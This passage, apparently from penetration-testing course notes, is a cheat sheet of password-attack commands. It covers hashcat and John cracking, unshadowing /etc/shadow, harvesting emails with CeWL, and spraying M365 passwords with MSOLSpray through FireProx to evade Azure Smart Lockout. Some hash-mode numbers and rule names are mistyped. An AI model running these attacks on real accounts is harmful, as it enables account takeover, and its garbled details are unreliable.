<td>hashcat xxx.hashes --identify --user</td>
<td>Identify hashes in .hashes file but tell hashcat that there’s a
username attached to the front of the hash too.</td>
</tr>
<tr>
<td>hashcat .htpasswd --user wordlist.txt</td>
<td>Auto crack password hash file</td>
</tr>
<tr>
<td>hashcat xxx.hashes --show --user --left</td>
<td><p>--show = show password</p>
<p>--user = show user also</p>
<p>--left = show remaining hashes uncracked</p></td>
</tr>
<tr>
<td>hashcat -a 0 -m 1500 xxx.hashes
/usr/share/wordlists/passwords.txt</td>
<td><p>-a 0 = crack password using wordlist</p>
<p>-m 15000 = DES</p></td>
</tr>
<tr>
<td>hashcat -a 0 crackthis.txt /usr/share/wordlists/passwords.txt -r
/opt/hashcat/rules/best64.rule</td>
<td><p>-a 0 = crack password using wordlist</p>
<p>-r /…/base64.rule = apply base64 rule for extra permutations</p></td>
</tr>
<tr>
<td>hashcat -a 3 wow.ntds ?u?l?l?l?l?l?l?d</td>
<td><p>-a 3 = brute force</p>
<p>?u = small U, is upper case A to Z</p>
<p>?l = small L, is lower case a to z</p>
<p>?d = small d, 0 to 9</p></td>
</tr>
<tr>
<td>hashcat -m 1800 -a 3 merge ?u?l?l?l?l?l?l?l?d</td>
<td><p>-m 1800 = Unix $6$ SHA512</p>
<p>-a 3 = brute force mode</p>
<p>?u = upper case</p>
<p>?l = lowercase letter</p>
<p>?d = number</p>
<p>Press s key to get updates</p></td>
</tr>
<tr>
<td>hashcat -m 1400 --user -a 0 /tmp/hashes.txt
/usr/share/wordlists/passwords.txt</td>
<td><p>-m 1400 = SHA256</p>
<p>--user = username is in the file too</p>
<p>-a 0 = wordlist mode</p></td>
</tr>
<tr>
<td>hashcat -a 6 crackthis.txt /usr/share/wordlists/passwords.txt
?u?l?l?l?l?l?d?d</td>
<td><p>-a 6 = hybrid wordlist + mask attack</p>
<p>?u?l?l?l?l?l?d?d = one uppercase, 5 lowercase, 2 digits</p></td>
</tr>
<tr>
<td>hashcat --identify hashes.txt</td>
<td><p>Identify hash types in hashes.txt</p>
<p>If usernames are appended before hashes and hashcat can’t identify,
use --user to indicate that a username accompanies the password hash
data</p></td>
</tr>
<tr>
<td>Hashcat hashes selection</td>
<td><p>-m 500 = Unix $1$ MD5</p>
<p>-m 1500 = Unix DES</p>
<p>-m 3200 = Unix $2a$ Blowfish</p>
<p>-m 7400 = Unix $5$ SHA256</p>
<p>-m 1800 = Unix $6$ SHA512</p>
<p>-m 1000 = NTLM</p>
<p>-m 5600 = NetNTLM</p>
<p>-m 5600 = NTLMv2</p>
<p>-m 7500 = Kerberos or AS-REQ pre-auth</p>
<p>-m 200 = MySQL323</p>
<p>-m 300 = MySQL4.1/MySQL5</p>
<p>-m 11200 = MySQL CRAM (SHA1)</p>
<p>-m 7401 = MySQL $A$ (sha256crypt)</p>
<p>-m 131 = MSSQL (2000)</p>
<p>-m 132 = MSSQL (2005)</p>
<p>-m 1731 = MSSQL (2012, 2014)</p></td>
</tr>
<tr>
<td>Hashcat mask selection</td>
<td><p>?l = small L, is lower case a to z</p>
<p>?u = small U, is upper case A to Z</p>
<p>?d = small d, 0 to 9</p>
<p>?s = small s, symbols like ! @ #</p>
<p>?a = all the above</p>
<p>?b = hex format 0x00 to 0xff</p></td>
</tr>
</tbody>
</table>

## 

## Password Guessing JOHN Commands

If need to merge passwd and shadow, look at Wordlists Commands section

<table>
<colgroup>
<col style="width: 48%" />
<col style="width: 51%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td><p>python3 /opt/john/run/office2john.py &lt;name&gt;.xlsx &gt;
excelhash</p>
<p>john --wordlist=/usr/share/wordlists/passwords.txt excelhash</p>
<p>john --show excelhash</p></td>
<td><p>Extract Excel hash</p>
<p>Then crack it</p>
<p>Then show cracked hash</p></td>
</tr>
<tr>
<td>john --format=xx --wordlist=&lt;wordlist&gt; merge</td>
<td><p>Crack hashes in “merge”</p>
<p>Many other hashtypes</p>
<p>crypt</p>
<p>md5</p>
<p>raw-md5</p>
<p>raw-sha1</p>
<p>raw-sha256</p>
<p>raw-sha386</p>
<p>nt</p>
<p>netntlm</p>
<p>netntlmv2</p></td>
</tr>
<tr>
<td><p>unshadow passwd shadow &gt; merge</p>
<p><em>passwd must come before shadow, else you get rubbish</em></p>
<p>Look at the $&lt;letter&gt;$ after the username:</p>
<ul>
<li><p>$y$ is yescrypt</p></li>
<li><p>$1$ is MD5</p></li>
<li><p>$2a$ is Blowfish</p></li>
<li><p>$5$ is SHA256</p></li>
<li><p>$6$ is SHA512</p></li>
</ul>
<p>john --format=crypt --wordlist=&lt;wordlist&gt; merge</p></td>
<td><p>Merge passwd and shadow file</p>
<p>Then</p></td>
</tr>
</tbody>
</table>

## M365 Password Attack Commands

<table>
<colgroup>
<col style="width: 48%" />
<col style="width: 51%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td>/opt/cewl/cewl.rb -d 8 -w words.txt -e –email_file email.txt <a
href="http://test.com">http://test.com</a></td>
<td><p>-d 8 to spider up to 8 URLs in</p>
<p>-w to save unique words to words.txt</p>
<p>-e to collect email addresses</p>
<p>--email_file to save collected email addresses to email.txt</p></td>
</tr>
<tr>
<td><p>pwsh</p>
<p>Import-Module /opt/MSOLSpray/MSOLSpray.ps1</p>
<p>Invoke-MSOLSpray -UserList email.txt -Password P@ssw0rd</p></td>
<td><p>Assuming you’re starting from a linux machine.</p>
<p>Email.txt taken from cewl step above</p></td>
</tr>
<tr>
<td><p>Get-Content /home/sec504/.aws/credentials</p>
<p>export AWS_ACCESS_KEY_ID=ACCESS_KEY</p>
<p>export AWS_SECRET_ACCESS_KEY=SECRET_KEY</p>
<p>sudo fire.py --command create --url http://targetURL</p>
<p>Copy the returned “execute-api amazonaws” URL</p>
<p>Invoke-MSOLSpray -UserList ./email.txt -Password P@ssw0rd -URL
&lt;amazonaws api URL&gt; -OutFile ~/msolspray.txt</p>
<p>Get-Content ~/msolspray.txt</p></td>
<td>FireProx to use AWS API Gateway to bypass Azure Smart Lockout</td>
</tr>
<tr>
<td><p>Get-Content ~/msolspray.txt | ForEach { ($_ -split ‘ ‘)[6] } |
Out-File ~/validusers.txt</p>
<p>OR</p>
<p>cat msolspray.txt | cut -d “ “ -f 7 &gt; validusers.txt</p>
<p>THEN</p>
<p>Invoke-MSOLSpray -UserList ./validusers.txt -Password newPassword
-URL &lt;amazonaws api URL&gt;</p></td>
<td><p>Extract valid usernames after password spray</p>
<p>Then repeat Invoke-MSOLSpray</p>
<p>If need to combine wordlists, look at Wordlists commands
section</p></td>
</tr>
</tbody>
</table>

## Wordlists Commands

<table>
<colgroup>
<col style="width: 58%" />
<col style="width: 41%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td><p>/usr/share/dirb/wordlists</p>
<p>/usr/share/dirbuster/wordlists</p>
<p>/usr/share/wordlists</p>
<p>/usr/share/metasploit-framework/data/wordlists</p>
<p>find / -name “*.txt” 2&gt;/dev/null</p></td>
<td>Common location for wordlists</td>
</tr>
<tr>
<td><p>while read -r firstname; do</p>
<p>while read -r lastname; do</p>
<p>echo "${firstname}.${lastname}"</p>
<p>done &lt; lastname.txt</p>
<p>done &lt; firstname.txt &gt; output.txt</p></td>
<td><p>Combine wordlists in bash</p>
<p>Add extra stuff after {lastname} to create email address!</p></td>
</tr>
</tbody>
</table>

## Unix /etc/passwd encryption

<table>
<colgroup>
<col style="width: 48%" />
<col style="width: 51%" />
</colgroup>
<thead>
<tr>
<th>$1$ MD5</th>
<th>hashcat -m 500</th>
</tr>
</thead>
<tbody>
<tr>
<td>descrypt DES</td>
<td>hashcat -m 1500</td>
</tr>
<tr>
<td>$2a$ Blowfish</td>
<td>hashcat -m 3200</td>
</tr>
<tr>
<td>$5$ SHA256</td>
<td>hashcat -m 7400</td>
</tr>
<tr>
<td>$6$ SHA512</td>
<td>hashcat -m 1800</td>
</tr>
<tr>
<td><p>copy /etc/passwd /../passwd</p>
<p>copy /etc/shadow /../shadow</p>
<p>cd ..</p>
<p>unshadow passwd shadow &gt; merge</p></td>
<td>Merge passwd and shadow file together</td>
</tr>
</tbody>
</table>
